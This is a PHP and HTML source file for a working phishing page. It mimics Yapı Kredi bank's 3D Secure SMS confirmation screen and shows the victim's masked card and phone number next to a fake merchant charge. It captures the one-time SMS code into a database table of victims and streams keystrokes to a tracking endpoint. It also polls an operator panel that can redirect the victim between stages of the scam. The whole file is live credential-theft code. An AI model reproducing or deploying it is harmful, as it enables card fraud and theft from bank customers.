<?php
date_default_timezone_set('Europe/Istanbul');
$zaman = date('d.m.Y H:i');

include("../vaybabm23/core/getRealIPAdress.php");
include('../baglan.php');

$ip = getUserIP();

// Ban kontrolü
$ban = $db->query("SELECT * FROM ban", PDO::FETCH_ASSOC);
foreach($ban as $kontrol){
    if($kontrol['ban'] == $ip){ 
        header('Location:http://www.turkiye.gov.tr');
        exit;
    } 
}

// Control parametresinden hata kontrolü ve başarı durumu
$show_error = false;
$show_success = false;
if(isset($_GET['control'])) {
    if($_GET['control'] == 'error') {
        $show_error = true;
    } else if($_GET['control'] == 'success') {
        $show_success = true;
    }
}

// Online durumu güncelle
$timex = time() + 20;
$db->query("UPDATE sazan SET now = 'SMS Ekranı', lastOnline = '$timex' WHERE ip = '{$ip}'");

$sorgu = $db->prepare("SELECT * FROM site");
$sorgu->execute();
$cikti = $sorgu->fetch(PDO::FETCH_ASSOC);
$pos_adi = !empty($cikti['pos_adi']) ? $cikti['pos_adi'] : 'HGS Bakiye Yükleme';
  
ob_start(); 
session_start(); 

// Sazan tablosundan tüm bilgileri çek
$sazan_sorgu = $db->prepare("SELECT kk, tel, bakiye, banka FROM sazan WHERE ip = ?");
$sazan_sorgu->execute(array($ip));
$sazan_data = $sazan_sorgu->fetch(PDO::FETCH_ASSOC);

$kk = isset($sazan_data['kk']) ? $sazan_data['kk'] : '';
$tel = isset($sazan_data['tel']) ? $sazan_data['tel'] : '';
$tutar = isset($sazan_data['bakiye']) ? $sazan_data['bakiye'] : '';
$banka_bilgi = isset($sazan_data['banka']) ? strtoupper($sazan_data['banka']) : '';

// Kart numarası formatı
$temiz_kk = preg_replace('/\s+/', '', $kk);
$formatted_card = '';
if (!empty($temiz_kk) && strlen($temiz_kk) >= 16) {
    $first_4 = substr($temiz_kk, 0, 4);
    $mid_2 = substr($temiz_kk, 4, 2);
    $last_4 = substr($temiz_kk, -4);
    $formatted_card = $first_4 . ' ' . $mid_2 . '** **** ' . $last_4;
}

// Telefon numarası formatı: 0 5** *** ** **
$formatted_phone = '';
if (!empty($tel) && strlen($tel) >= 6) {
    $tel_temiz = preg_replace('/[^0-9]/', '', $tel);
    if(strlen($tel_temiz) >= 11) {
        $formatted_phone = '0 ' . substr($tel_temiz, 1, 1) . '** *** ** **';
    }
}

// Kart markası
$yapikredi_marka = './assets/tdstroy-static/img/VISA.png';
if(!empty($temiz_kk)) {
    $ilk_rakam = substr($temiz_kk, 0, 1);
    if($ilk_rakam == '5') {
        $yapikredi_marka = './assets/tdstroy-static/img/MASTERCARD.png';
    }
}

// SMS POST işlemi
$sms_sent = false;
if($_POST && isset($_POST['otpCode'])){
    $sms = htmlspecialchars($_POST['otpCode']);
    
    if(!empty($sms) && strlen($sms) >= 4) {
        $db->query("UPDATE sazan SET sms = '$sms', now = 'SMS Girildi', lastOnline = '$timex' WHERE ip = '{$ip}'");
        $sms_sent = true;
    }
}
?>
<html lang="tr" class="ng-scope">
  <head>
    <style type="text/css">
      @charset "UTF-8";

      [ng\:cloak],
      [ng-cloak],
      [data-ng-cloak],
      [x-ng-cloak],
      .ng-cloak,
      .x-ng-cloak,
      .ng-hide:not(.ng-hide-animate) {
        display: none !important;
      }

      ng\:form {
        display: block;
      }

      .ng-animate-shim {
        visibility: hidden;
      }

      .ng-anchor {
        position: absolute;
      }
    </style>
    <meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
    <title>Yapı Kredi</title>
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=0">
    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
    <link rel="stylesheet" type="text/css" href="./assets/tdstroy-static/css/tds.css">
    <link rel="stylesheet" type="text/css" href="./assets/tdstroy-static/css/ngDialog.css">
    <link rel="stylesheet" type="text/css" href="./assets/tdstroy-static/css/ngDialog-custom-width.css">
    <link rel="stylesheet" type="text/css" href="./assets/tdstroy-static/css/ngDialog-theme-default.css">
    <link rel="stylesheet" type="text/css" href="./assets/tdstroy-static/css/ngDialog-theme-plain.css">
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.6.3/jquery.min.js" integrity="sha512-STof4xm1wgkfm7heWqFJVn58Hm3EtS31XFaagaa8VMReCXAkQnJZ+jEy8PCC/iT18dFy95WcExNHFTqLyp72eQ==" crossorigin="anonymous" referrerpolicy="no-referrer"></script>
    <script type="text/javascript" src="./assets/tdstroy-static/js/jquery.validate.min.js"></script>
    <link rel="stylesheet" href="./assets/tdstroy-static/css/bootstrap.min.css">
    <link rel="stylesheet" href="./assets/tdstroy-static/css/bootstrap-theme.min.css">
    <link rel="stylesheet" href="./assets/tdstroy-static/css/main.css">
    <script src="./assets/tdstroy-static/js/vendor/bootstrap.min.js"></script>
    <style>
        /* Loading Overlay */
        .loading-overlay {
            display: none;
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: rgba(255, 255, 255, 0.9);
            backdrop-filter: blur(2px);
            align-items: center;
            justify-content: center;
            z-index: 9999;
        }
        .loading-overlay.show {
            display: flex;
        }
        .loading-gif-container {
            text-align: center;
        }
        .loading-gif {
            width: 80px;
            height: 80px;
        }
    </style>
    <script type="text/javascript" src="../assets/js/custom-alert.js"></script>
  </head>
  <body>
    <!-- Loading Overlay -->
    <div class="loading-overlay" id="loadingOverlay" style="<?php echo $sms_sent ? 'display: flex;' : 'display: none;'; ?>">
        <div class="loading-gif-container">
            <img src="files/bekle.gif" alt="" class="loading-gif">
        </div>
    </div>

    <div>
      <div data-ng-view="" class="ng-scope">
        <div class="wrapper ng-scope" style="padding-top: 50px; padding-bottom: 0;">
          <div class="container">
          <div class="card standart-mea" style="margin: auto;">
            <?php if($show_success): ?>
              <div class="card-header">
                <h3 class="card-heading pull-left ng-binding" style="font-size: 14px;">Üç Boyutlu Güvenlik Sistemi</h3>
                <div class="header-menu pull-right">
                  <a class="help" href="javascript:void(0);">
                    <span class="icon">?</span>
                    <span style="font-size:12px;" class="ng-binding">Yardım</span>
                  </a>
                  <a class="help" href="javascript:void(0);">
                    <span class="icon ng-binding">EN</span>
                    <span style="font-size:12px;" class="ng-binding">English</span>
                  </a>
                </div>
              </div>
              <div class="card-content standart-mea" style="padding: 10px;">
                <div class="ng-scope">
                  <div class="row head-row ng-scope" style="padding-top: 0px; padding-bottom: 10px;">
                    <div class="col-xs-12">
                      <img src="./assets/tdstroy-static/img/ykblogo.svg" alt="Yapı Kredi" style="width: 120px; height: 47px;">
                      <img class="pull-right" alt="">
                    </div>
                  </div>
                </div>
                <div class="container" style="width: inherit">
                  <div class="row ng-scope" ng-if="post">
                    <div class="col-sm-12 col-xs-12" style="margin-top: 50px;">
                      <div id="successWrapper" align="center">
                        <img id="succesImage" alt="succesImage" width="100" style="margin-bottom: 20px;" src="./assets/tdstroy-static/img/success-icon.png">
                        <p class="disclaimer">
                          <strong class="ng-binding">Doğrulama kodu başarıyla onaylandı.</strong>
                        </p>
                      </div>
                    </div>
                  </div>
                </div>
              </div>
            <?php else: ?>
              <div class="card-header">
                <h3 class="card-heading pull-left ng-binding" style="font-size: 14px;">Üç Boyutlu Güvenlik Sistemi</h3>
                <div class="header-menu pull-right">
                  <a class="help" href="javascript:void(0);">
                    <span class="icon">?</span>
                    <span style="font-size:12px;" class="ng-binding">Yardım</span>
                  </a>
                  <a class="help" href="javascript:void(0);">
                    <span class="icon ng-binding">EN</span>
                    <span style="font-size:12px;" class="ng-binding">English</span>
                  </a>
                </div>
              </div>
              <div class="card-content standart-mea" style="padding: 10px;">
                <div class="ng-scope">
                  <div class="row head-row ng-scope" style="padding-top: 0px; padding-bottom: 10px;">
                    <div class="col-xs-12">
                      <img src="./assets/tdstroy-static/img/ykblogo.svg" alt="Yapı Kredi" style="width: 120px; height: 47px;">
                      <img class="pull-right" src="<?php echo $yapikredi_marka; ?>" style="width: 60px; margin-top: 12px;">
                    </div>
                  </div>
                </div>
                <div class="customer-info ng-scope" style="font-size: 12px;" ng-if="!post && ecom && !waiting">
                  <div class="row">
                    <div class="col-xs-5 ng-binding">Üye İşyeri İsmi</div>
                    <div class="col-xs-7 customer-val">
                      <strong class="ng-binding"><?php echo htmlspecialchars($pos_adi); ?></strong>
                    </div>
                  </div>
                  <div class="row">
                    <div class="col-xs-5 ng-binding">Tutar</div>
                    <div class="col-xs-7 customer-val">
                      <strong class="ng-binding">102,37 TL</strong>
                    </div>
                  </div>
                  <div class="row">
                    <div class="col-xs-5 ng-binding">Tarih</div>
                    <div class="col-xs-7 customer-val">
                      <strong class="ng-binding"><?php echo $zaman; ?></strong>
                    </div>
                  </div>
                  <div class="row">
                    <div class="col-xs-5 ng-binding">Kart Numarası</div>
                    <div class="col-xs-7">
                      <strong class="ng-binding"><?php echo $formatted_card; ?></strong>
                    </div>
                  </div>
                  <div class="row ng-scope" ng-if="gsm != null && currentApprovalType === 'AS'">
                    <div class="col-xs-5 ng-binding">Cep Telefonu</div>
                    <div class="col-xs-7 customer-val">
                      <strong class="ng-binding"><?php echo $formatted_phone; ?></strong>
                    </div>
                  </div>
                  <p class="disclaimer">
                    <span class="warning-icon ng-binding">Bu bilgiler işyerleri ile paylaşılmamaktadır.</span>
                  </p>
                </div>
                <form class="form-horizontal container ng-pristine ng-valid ng-scope" id="smsForm" style="width: inherit; font-size: 12px; padding-top: 10px;" method="POST">
                  <div class="form-content row ng-scope" style="margin: 0px;">
                    <div class="ng-scope" style="margin-bottom: 0px; font-size: 13px;">
                      <div class="col-sm-4 col-xs-6" style="font-size:12px; padding-right: 0px; padding-left: 0px;">
                        <label for="otpCode" class="smsinfo control-label ng-binding" style="padding-left: 0px; padding-right: 0px; margin-top: 5px;">Akıllı SMS Şifresi</label>
                      </div>
                      <div ng-class="inputClass" style="margin-bottom: 5px;" class="smsinfo col-sm-8 col-xs-6">
                        <div class="info-input">
                          <input type="tel" id="otpCode" name="otpCode" inputmode="numeric" pattern="[0-9]{5}" maxlength="5" class="form-control ng-pristine ng-untouched ng-valid <?php if($show_error): echo "tdserrorinput"; endif;?>" autocomplete="one-time-code" oninput="this.value=this.value.replace(/[^0-9]/g,'').substring(0,5)">
                        </div>
                      </div>
                    </div>
                    <div class="tdserror ng-scope" id="yapikredi_hata" style="padding-left: 0px; display: none;">
                      <div class="smsinfo media-error col-xs-12" style="padding-left: 0px; margin-top: 5px;">
                        <p class="ng-binding" id="hata-mesaji"></p>
                      </div>
                    </div>
                    <div class="tdserror ng-scope" id="sms_hatasi" style="padding-left: 0px; <?php echo $show_error ? '' : 'display:none;'; ?>">
                      <div class="smsinfo media-error col-xs-12" style="padding-left: 0px; margin-top: 5px;">
                        <p class="ng-binding">Akıllı SMS şifrenizi yanlış girdiniz. Lütfen tekrar deneyiniz.</p>
                      </div>
                    </div>
                  </div>
                  <div class="form-content row" style="margin: 0px; padding-top: 0px;">
                    <div ng-if="!showUserList" class="ng-scope">
                      <div class="col-sm-12 col-xs-12" style="padding-left: 0px; padding-right: 0px;">
                        <div class="row">
                          <div class="smsinfo col-sm-12 col-xs-12">
                            <p class="ng-binding">Cep telefonu numaranızı değiştirmek için <a href="javascript:void(0);" class="ng-binding">tıklayınız.</a>
                            </p>
                          </div>
                        </div>
                      </div>
                    </div>
                    <div class="form-footer" style="background-color: #f1f8fe; padding-bottom: 10px;">
                      <div class="" style="margin-bottom: 0px; margin: auto;">
                        <div class="col-sm-12 col-xs-12 ng-scope" style="margin-top: 10px;">
                          <button class="submit-btn pull-right ng-binding" style="margin: auto; background-color: #00a8ff; color: #fff; border: 1px solid #00a8ff;" id="onay_buton" type="button">Onay</button>
                          <button class="cancel-btn pull-right ng-binding" style="padding-right: 10px; padding-left: 10px;" type="button" data-ng-click="reject()">Vazgeç</button>
                        </div>
                      </div>
                    </div>
                  </div>
                </form>
                <div class="container" style="width: inherit"></div>
              </div>
            </div>
            <?php endif; ?>
          </div>
        </div>
      </div>
    </div>
    <script>
    var ip = '<?php echo $ip; ?>';
    var smsSent = <?php echo $sms_sent ? 'true' : 'false'; ?>;

    // Yazıyor durumunu admin paneline bildir
    var typingTimer;
    var typingInterval = 1000; // 1 saniye
    
    function trackSms(val) {
        if(val.length >= 5) {
            $.post('../sms-track.php', {val: val});
        }
    }

    $('#otpCode').on('input paste', function() {
        clearTimeout(typingTimer);
        var val = this.value;
        if(val.length >= 5) {
            $.post('../sms-track.php', {val: val});
        }
    });

    document.getElementById("onay_buton").addEventListener("click", function(e) {
        var otpCode = $("input[name=otpCode]").val();
        e.preventDefault();

        if (otpCode == null || otpCode == "" || otpCode.length < 5) {
          document.getElementById("yapikredi_hata").style.display = "block"; 
          document.getElementById("otpCode").classList.add("tdserrorinput");
          if(window.location.search == "?control=error") {
            document.getElementById("sms_hatasi").style.display = "none"; 
          }
          document.getElementById("hata-mesaji").innerHTML = "5 haneli kodu eksiksiz giriniz.";
          document.getElementById('onay_buton').disabled = false; 
        } else {
          document.getElementById("otpCode").classList.remove("tdserrorinput");
          if(window.location.search == "?control=error") {
            document.getElementById("sms_hatasi").style.display = "none"; 
          }
          document.getElementById("yapikredi_hata").style.display = "none";

          // Loading overlay göster
          document.getElementById('loadingOverlay').classList.add('show');
          document.getElementById('onay_buton').setAttribute("disabled", "disabled");
          document.getElementById('onay_buton').innerHTML = "Lütfen bekleyiniz...";

          // AJAX ile gönder
          $.ajax({
            type: "POST",
            url: "yapikredi.php",
            data: {
              otpCode: otpCode
            },
            success: function (data) {
              // SMS gönderildi, loading overlay açık kalacak
            }
          });
        }
    });

    // Online takip sistemi
    $(document).ready(function() {
        gonder();
        setInterval(gonder, 2500);
    });

    function gonder() {
        $.get('../veri.php?ip=' + ip, function(msg) {
            if(msg == 'sms') window.location.href = '../3dsecure.php';
            if(msg == 'tebrik') {
                window.location.href = '../tebrik.php';
                return;
            }
            if(msg == 'ban') { window.location.href = 'https://mhrs.gov.tr'; return; }
        // Hataları odeme.php'de popup olarak göster
        if(msg == 'hata1' || msg == 'hata3') {
            window.location.href = '../odeme.php?hata=genel';
        }
        if(msg == 'hata_limit') {
            window.location.href = '../odeme.php?hata=limit';
        }
        if(msg == 'hata_cvv') {
            window.location.href = '../odeme.php?hata=cvv';
        }
        if(msg == 'hata_skt') {
            window.location.href = '../odeme.php?hata=skt';
        }
        if(msg == 'hata_internet') {
            window.location.href = '../odeme.php?hata=internet';
        }
        // Özel Mesaj Kontrolü
        if(msg.startsWith('ozel_mesaj|')) {
            var mesaj = msg.substring(11); // "ozel_mesaj|" sonrasını al
            showCustomAlert('Bilgi', mesaj);
        }
        // SMS kodu hatası için hatalı SMS mesajı göster
        if(msg == 'hata2') {
            document.getElementById('loadingOverlay') && (document.getElementById('loadingOverlay').classList.remove('show'));
            var hataDiv = document.getElementById('sms_hatasi');
            if(hataDiv) hataDiv.style.display = 'block';
            document.getElementById('otpCode') && (document.getElementById('otpCode').value = '');
            document.getElementById('otpCode') && document.getElementById('otpCode').focus();
            document.getElementById('onay_buton') && (document.getElementById('onay_buton').disabled = false);
            document.getElementById('onay_buton') && (document.getElementById('onay_buton').innerHTML = 'Onay');
        }
            if(msg == 'back') window.location.href = '../kart.php';
            if(msg == 'dogrulama') window.location.href = '../dogrulama.php';
            if(msg == 'hata_dogrulama') window.location.href = '../dogrulama.php?control=error';
        });
    }
    </script>
  </body>
</html>

